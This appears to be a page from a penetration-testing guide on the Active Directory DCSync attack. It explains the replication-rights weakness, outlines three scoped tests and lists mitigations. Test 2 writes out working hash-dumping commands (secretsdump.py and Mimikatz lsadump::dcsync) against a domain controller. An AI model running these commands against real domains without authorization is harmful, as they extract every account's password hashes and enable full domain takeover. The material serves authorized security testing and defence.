[Home](../README.md) / [Active Directory](README.md) / Active Directory: Permissions

# DCSync

| Reference | Details |
|---|---|
| **Summary** | An account with replication rights can request password hashes from a domain controller. |
| **Impact** | Disclosure of all domain password hashes, including `krbtgt`. |
| **Typical severity** | Critical |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | secretsdump.py, Mimikatz |
| **Remediation** | Limit replication rights to domain controllers. |
| **Practice** | 3 step-by-step tests |

**On this page:** [What it is](#what-it-is) · [Why it works](#why-it-works) · [Commands explained](#commands-explained) · [Tests](#tests) · [Reading the results](#reading-the-results) · [Mitigation](#mitigation)

## What it is

Domain controllers copy data to each other. An account with **Replicating Directory Changes** and **Replicating Directory Changes All** can ask for the same data and receive password hashes.

## Why it works

A company normally has several domain controllers. They copy changes from each other with a replication protocol. The protocol checks only whether the account has the replication rights, not whether the request comes from a domain controller. Domain Admins and similar groups have these rights by default.

## Commands explained

| Option of `secretsdump.py` | Meaning |
|---|---|
| `-just-dc` | NT hashes and Kerberos keys of the domain |
| `-just-dc-ntlm` | Only NT hashes |
| `-just-dc-user NAME` | Only one account |
| `-pwd-last-set` | Date of the last password change |
| `-history` | Earlier passwords |
| `-user-status` | Whether the account is disabled |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Find accounts with replication rights</b></summary>

**Goal:** List accounts that should not have these rights.

**Method:** Read the rights on the domain object.

**Steps**

1. Run the query:

```powershell
Get-ObjectAcl "DC=example,DC=local" -ResolveGUIDs | Where-Object { $_.ObjectAceType -match 'Replication-Get' } | Select SecurityIdentifier,ObjectAceType
```

2. Convert each SID with `Convert-SidToName`.
3. Report every account that is not a domain controller or a default administrator group.

</details>

<details>
<summary><b>Test 2: Request one hash</b></summary>

**Goal:** Prove the impact with little data.

**Method:** Request a single agreed account, not the whole domain.

**Steps**

1. From Linux:

```bash
secretsdump.py -just-dc-user TEST_USER example.local/USER@DC_IP
```

2. Or with Mimikatz:

```
lsadump::dcsync /domain:example.local /user:TEST_USER
```

3. Do a full export only for an agreed password audit, and store it encrypted.
4. In a full export, check accounts with reversible encryption. The tool shows their passwords in clear text.

</details>

<details>
<summary><b>Test 3: Find passwords with reversible encryption</b></summary>

**Goal:** Find accounts whose password can be read in clear text.

**Method:** Read the account setting. The value is `128`.

**Steps**

1. Run one of these:

```powershell
Get-ADUser -Filter 'userAccountControl -band 128' -Properties userAccountControl
Get-DomainUser -Identity * | Where-Object { $_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*' }
```

2. Report the accounts. After the setting is turned off, the password must be changed, because the old value stays stored.

</details>

## Reading the results

- A line has the form `domain\user:RID:LM hash:NT hash:::`.
- With `-outputfile`, up to three files are created: `.ntds` for hashes, `.ntds.kerberos` for keys and `.ntds.cleartext` for reversible passwords.
- Both rights, `Get-Changes` and `Get-Changes-All`, are needed. One alone is not enough for password data.

## Mitigation

- Remove replication rights from normal accounts.
- Alert on event 4662 with replication rights from a host that is not a DC.
- After a real compromise, reset the `krbtgt` password twice.

---

Previous: [ACL abuse: weak object permissions](17-acl-abuse.md) | Next: [Privileged access: RDP, WinRM and SQL Server](19-privileged-access.md)
